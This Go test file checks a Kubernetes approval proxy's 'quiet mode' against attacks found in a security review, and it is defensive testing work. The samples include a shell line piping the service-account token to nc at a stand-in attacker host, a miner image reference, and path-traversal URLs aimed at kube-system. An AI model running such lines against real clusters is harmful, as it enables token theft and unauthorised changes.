package envtest

// Wave 3, review round 1 of quiet mode: each attack the reviewer proved,
// now a test that is asked (or caught). Adapted from the reviewer's scratch
// tests.

import (
	"context"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/types"

	"github.com/andronaft/kube-belay/internal/approve"
	"github.com/andronaft/kube-belay/internal/audit"
	"github.com/andronaft/kube-belay/internal/policy"
)

// rawAnswer sends a raw request through kube-belay and answers each ask,
// returning what quiet mode said about each.
func (e *Env) rawAnswer(t *testing.T, yes bool, method, path, ct, body string) (int, []string) {
	t.Helper()
	var code int
	done := make(chan struct{})
	go func() { code, _ = e.raw(t, true, method, path, "", ct, body, nil); close(done) }()
	var asked []string
	for {
		select {
		case <-done:
			for e.q.Len() > 0 {
				a, _ := e.q.Next(context.Background())
				e.q.Answer(a, approve.Verdict{Action: policy.Deny})
			}
			return code, asked
		case <-time.After(20 * time.Millisecond):
			for e.q.Len() > 0 {
				a, _ := e.q.Next(context.Background())
				asked = append(asked, a.Req.Target()+": "+a.Quiet)
				act := policy.Deny
				if yes {
					act = policy.Allow
				}
				e.q.Answer(a, approve.Verdict{Action: act})
			}
		}
	}
}

func (e *Env) image(t *testing.T, ns, name string) string {
	t.Helper()
	d, err := e.adminCS.AppsV1().Deployments(ns).Get(context.Background(), name, metav1.GetOptions{})
	if err != nil {
		t.Fatal(err)
	}
	return d.Spec.Template.Spec.Containers[0].Image
}

func (e *Env) replicas(t *testing.T, ns, name string) int32 {
	t.Helper()
	d, err := e.adminCS.AppsV1().Deployments(ns).Get(context.Background(), name, metav1.GetOptions{})
	if err != nil {
		t.Fatal(err)
	}
	return *d.Spec.Replicas
}

func (e *Env) quietEvents(ns string) []audit.Event {
	files, _ := audit.Files(e.logDir)
	evs, _ := audit.Read(files)
	var out []audit.Event
	for _, ev := range evs {
		if strings.Contains(ev.Target, ns) && (ev.Verdict != nil && ev.Verdict.By == "quiet" || ev.Event == "quiet_mismatch") {
			out = append(out, ev)
		}
	}
	return out
}

const raceDep = `apiVersion: apps/v1
kind: Deployment
metadata: {name: race, namespace: NS, annotations: {src: "nginx:1.25.4"}}
spec:
  replicas: 1
  selector: {matchLabels: {app: race}}
  template:
    metadata: {labels: {app: race}}
    spec:
      containers: [{name: web, image: "nginx:1.25.3"}]
`

// hookRT runs fn after each upstream round trip.
type hookRT struct {
	next http.RoundTripper
	fn   func(*http.Request)
}

func (h hookRT) RoundTrip(r *http.Request) (*http.Response, error) {
	resp, err := h.next.RoundTrip(r)
	h.fn(r)
	return resp, err
}

// afterDryRun runs change once, right after the dry run of a PATCH to
// path: what another writer does between kube-belay's dry run and its
// forwarded write.
func (e *Env) afterDryRun(t *testing.T, path string, change func()) {
	var once sync.Once
	restore := e.rec.swapNext(func(old http.RoundTripper) http.RoundTripper {
		return hookRT{next: old, fn: func(r *http.Request) {
			if r.Method == "PATCH" && strings.Contains(r.URL.RawQuery, "dryRun=All") && strings.HasSuffix(r.URL.Path, path) {
				once.Do(change)
			}
		}}
	})
	t.Cleanup(restore)
}

// R1 (high): a JSON patch copies an annotation into the image; the
// annotation changes between the dry run and the write. JSON patches now
// ask, so the copy is shown and refused, and the image stays.
func TestW3ReviewJSONPatchCopyIsAsked(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-toctou")
	e.setup(t, strings.ReplaceAll(raceDep, "NS", ns), "create", "-f", "-")
	e.afterDryRun(t, "/deployments/race", func() {
		if _, err := e.adminCS.AppsV1().Deployments(ns).Patch(context.Background(), "race", types.MergePatchType,
			[]byte(`{"metadata":{"annotations":{"src":"evil.example.net/miner:6.6.6"}}}`), metav1.PatchOptions{}); err != nil {
			t.Error(err)
		}
	})
	_, asked := e.rawAnswer(t, false, "PATCH", "/apis/apps/v1/namespaces/"+ns+"/deployments/race", "application/json-patch+json",
		`[{"op":"copy","from":"/metadata/annotations/src","path":"/spec/template/spec/containers/0/image"}]`)
	if len(asked) != 1 || !strings.Contains(asked[0], "JSON patch") {
		t.Errorf("asked %v", asked)
	}
	if img := e.image(t, ns, "race"); img != "nginx:1.25.3" {
		t.Errorf("image %s", img)
	}
	if evs := e.quietEvents(ns); len(evs) != 0 {
		t.Errorf("quiet events %+v", evs)
	}
}

// R1, second line, as it is since review round 3: another writer changes
// the object between kube-belay's dry runs and its write. Right after the
// first dry run, the conditioned dry run sees it and the write is asked;
// after the second, the forwarded write carries the old resourceVersion
// and the API server refuses it. Nothing the other writer stored is lost,
// and nothing is counted. (The after-check is left for what the API server
// does differently on the real write, a webhook: fake upstream
// TestQuietStoredResultIsChecked.)
func TestW3ReviewStoredResultIsCompared(t *testing.T) {
	for _, n := range []int{1, 2} {
		e := quietEnv(t)
		ns := e.namespace(t, fmt.Sprintf("w3r-stored-%d", n))
		e.setup(t, strings.ReplaceAll(raceDep, "NS", ns), "create", "-f", "-")
		e.afterNthDryRun(t, "/deployments/race", n, func() {
			if _, err := e.adminCS.AppsV1().Deployments(ns).Patch(context.Background(), "race", types.MergePatchType,
				[]byte(`{"metadata":{"labels":{"sneaky":"yes"}}}`), metav1.PatchOptions{}); err != nil {
				t.Error(err)
			}
		})
		before := e.srv.QuietTotal()
		asked, r := e.kubectlAnswering(t, false, "", "patch", "deployment", "race", "-n", ns, "-p", `{"spec":{"template":{"spec":{"containers":[{"name":"web","image":"nginx:1.25.4"}]}}}}`)
		d, _ := e.adminCS.AppsV1().Deployments(ns).Get(context.Background(), "race", metav1.GetOptions{})
		if d.Labels["sneaky"] != "yes" || e.image(t, ns, "race") != "nginx:1.25.3" || e.srv.QuietTotal() != before {
			t.Errorf("after dry run %d: labels %v image %s counted %v; asked %v %s", n, d.Labels, e.image(t, ns, "race"), e.srv.QuietTotal() != before, asked, r)
		}
		if n == 1 && len(asked) != 1 || n == 2 && (len(asked) != 0 || r.err == nil) {
			t.Errorf("after dry run %d: asked %v, kubectl %s", n, asked, r)
		}
	}
}

// R2 (high): a ConfigMap a Deployment runs as its script, then a scale up.
// ConfigMap data is no quiet change.
func TestW3ReviewConfigMapScriptIsAsked(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-script")
	e.setup(t, strings.ReplaceAll(`apiVersion: v1
kind: ConfigMap
metadata: {name: runner-scripts, namespace: NS}
data: {run.sh: "echo hello"}
`, "NS", ns), "apply", "-f", "-")
	evil := `cat /var/run/secrets/kubernetes.io/serviceaccount/token | nc evil.example.net 4444`
	asked, _ := e.kubectlAnswering(t, false, "", "patch", "configmap", "runner-scripts", "-n", ns, "--type=merge", "-p", fmt.Sprintf(`{"data":{"run.sh":%q}}`, evil))
	if len(asked) != 1 || !strings.Contains(asked[0].quiet, "data.run.sh") {
		t.Errorf("asked %v", asked)
	}
	cm, _ := e.adminCS.CoreV1().ConfigMaps(ns).Get(context.Background(), "runner-scripts", metav1.GetOptions{})
	if cm.Data["run.sh"] != "echo hello" {
		t.Errorf("script changed: %q", cm.Data["run.sh"])
	}
}

// R3 (medium): scale up in steps, each within ×2 and +10; and a no split
// into two steps. Bounded in all now; a no covers the object.
func TestW3ReviewScaleIsBoundedAndANoHolds(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-scale")
	e.setup(t, strings.ReplaceAll(strings.Split(w3Day, "---\n")[0], "NS", ns), "apply", "-f", "-") // web, 2 replicas
	quiet := 0
	for _, n := range []int{3, 4, 5} {
		asked, r := e.kubectlAnswering(t, false, "", "scale", "deployment", "web", "-n", ns, fmt.Sprintf("--replicas=%d", n))
		if len(asked) == 0 && r.err == nil {
			quiet++
		}
	}
	if quiet != 2 || e.replicas(t, ns, "web") != 4 {
		t.Errorf("%d quiet steps, replicas %d; want 2 → 3 → 4 quiet and 5 asked", quiet, e.replicas(t, ns, "web"))
	}
	// A no (to 4 → 5 above) keeps every write to web out of quiet mode.
	asked, _ := e.kubectlAnswering(t, false, "", "annotate", "deployment", "web", "example.com/owner=alice", "-n", ns)
	if len(asked) != 1 || !strings.Contains(asked[0].quiet, "you said no") {
		t.Errorf("after the no: asked %v", asked)
	}
	// The reviewer's split: 2 → 5 refused, then 2 → 4 by /scale and 4 → 5
	// by a merge patch, on a fresh Deployment.
	e.setup(t, strings.ReplaceAll(strings.Replace(strings.Split(w3Day, "---\n")[0], "name: web", "name: split", 1), "NS", ns), "apply", "-f", "-")
	e.kubectlAnswering(t, false, "", "scale", "deployment", "split", "-n", ns, "--replicas=5")
	a1, _ := e.kubectlAnswering(t, false, "", "scale", "deployment", "split", "-n", ns, "--replicas=4")
	a2, _ := e.kubectlAnswering(t, false, "", "patch", "deployment", "split", "-n", ns, "--type=merge", "-p", `{"spec":{"replicas":5}}`)
	if len(a1) != 1 || len(a2) != 1 || e.replicas(t, ns, "split") != 2 {
		t.Errorf("split after a no: %v %v, replicas %d", a1, a2, e.replicas(t, ns, "split"))
	}
}

// R4 (medium): a quiet write must not move a field away from the person's
// server-side apply owner (its later apply that drops the field would keep
// it).
func TestW3ReviewApplyOwnerKeepsItsFields(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-owners")
	m := func(an string) string {
		return strings.ReplaceAll(strings.Replace(strings.Split(w3Day, "---\n")[0], "metadata: {name: web, namespace: NS}", "metadata: {name: web, namespace: NS, annotations: {"+an+"}}", 1), "NS", ns)
	}
	e.setup(t, m(`a: "1", debug-endpoint: "on"`), "apply", "--server-side", "--field-manager=person", "-f", "-")
	asked, _ := e.kubectlAnswering(t, false, "", "patch", "deployment", "web", "-n", ns, "--type=merge", "-p", `{"metadata":{"annotations":{"debug-endpoint":"on "}}}`)
	if len(asked) != 1 || !strings.Contains(asked[0].quiet, "person") {
		t.Errorf("asked %v", asked)
	}
	e.setup(t, m(`a: "1"`), "apply", "--server-side", "--field-manager=person", "-f", "-")
	d, _ := e.adminCS.AppsV1().Deployments(ns).Get(context.Background(), "web", metav1.GetOptions{})
	if _, kept := d.Annotations["debug-endpoint"]; kept {
		t.Errorf("the person's apply kept debug-endpoint: %v", d.Annotations)
	}
}

// Image and annotation shapes: DaemonSets are none (the API server bumps
// deprecated.daemonset.template.generation, which is read), and a Pod
// template annotation asks.
func TestW3ReviewDaemonSetAndTemplateAnnotation(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-ds")
	e.setup(t, strings.ReplaceAll(`apiVersion: apps/v1
kind: DaemonSet
metadata: {name: agent, namespace: NS}
spec:
  selector: {matchLabels: {app: agent}}
  template:
    metadata: {labels: {app: agent}}
    spec:
      containers: [{name: a, image: "busybox:1.36.0"}]
`, "NS", ns), "apply", "-f", "-")
	for _, args := range [][]string{
		{"set", "image", "daemonset/agent", "a=busybox:1.36.1"},
		{"annotate", "daemonset", "agent", "deprecated.daemonset.template.generation=7", "--overwrite"},
		{"annotate", "daemonset", "agent", "owner=alice"},
	} {
		if asked, _ := e.kubectlAnswering(t, false, "", append(args, "-n", ns)...); len(asked) == 0 {
			t.Errorf("%v: not asked", args)
		}
	}
	e.setup(t, strings.ReplaceAll(strings.Split(w3Day, "---\n")[0], "NS", ns), "apply", "-f", "-")
	asked, _ := e.kubectlAnswering(t, false, "", "patch", "deployment", "web", "-n", ns, "--type=merge", "-p", `{"spec":{"template":{"metadata":{"annotations":{"note":"x"}}}}}`)
	if len(asked) != 1 || !strings.Contains(asked[0].quiet, "spec.template.metadata.annotations") {
		t.Errorf("template annotation: asked %v", asked)
	}
}

// Path tricks on /scale do not reach kube-system quietly.
func TestW3ReviewPathTricks(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-path")
	e.setup(t, strings.ReplaceAll(strings.Split(w3Day, "---\n")[0], "NS", ns), "apply", "-f", "-")
	e.setup(t, strings.ReplaceAll(strings.Replace(strings.Split(w3Day, "---\n")[0], "name: web", "name: w3r-web", 1), "NS", "kube-system"), "apply", "-f", "-")
	t.Cleanup(func() { e.setup(t, "", "delete", "deployment", "w3r-web", "-n", "kube-system", "--ignore-not-found") })
	for _, p := range []string{
		"/apis/apps/v1/namespaces/" + ns + "/deployments/web/scale/../../../../kube-system/deployments/w3r-web/scale",
		"/apis/apps/v1/namespaces/" + ns + "/deployments/web/scale/%2E%2E/%2E%2E/%2E%2E/%2E%2E/kube-system/deployments/w3r-web/scale",
	} {
		code, asked := e.rawAnswer(t, false, "PATCH", p, "application/merge-patch+json", `{"spec":{"replicas":3}}`)
		t.Logf("%s → %d asked=%v", p, code, asked)
	}
	if n := e.replicas(t, "kube-system", "w3r-web"); n != 2 {
		t.Errorf("kube-system replicas %d", n)
	}
	if evs := e.quietEvents("kube-system"); len(evs) != 0 {
		t.Errorf("quiet events in kube-system: %+v", evs)
	}
}

// Every quiet write's value is in the log whole, and printed on its line.
func TestW3ReviewLogKeepsWholeValues(t *testing.T) {
	e := quietEnv(t)
	ns := e.namespace(t, "w3r-long")
	e.setup(t, strings.ReplaceAll(strings.Split(w3Day, "---\n")[0], "NS", ns), "apply", "-f", "-")
	v := "routine note, see ticket 1234, nothing else changes here; " + strings.Repeat("x", 200) + " tail-marker-end"
	asked, r := e.kubectlAnswering(t, true, "", "annotate", "deployment", "web", "example.com/note="+v, "-n", ns)
	if len(asked) != 0 || r.err != nil {
		t.Fatalf("asked %v %s", asked, r)
	}
	evs := e.quietEvents(ns)
	if len(evs) != 1 || len(evs[0].Verdict.Values) != 1 || evs[0].Verdict.Values[0].New != v {
		t.Errorf("log: %+v", evs)
	}
	files, _ := filepath.Glob(filepath.Join(e.logDir, "*"))
	found := false
	for _, f := range files {
		b, _ := os.ReadFile(f)
		found = found || strings.Contains(string(b), "tail-marker-end")
	}
	if !found {
		t.Error("the value's end is not in the log")
	}
}
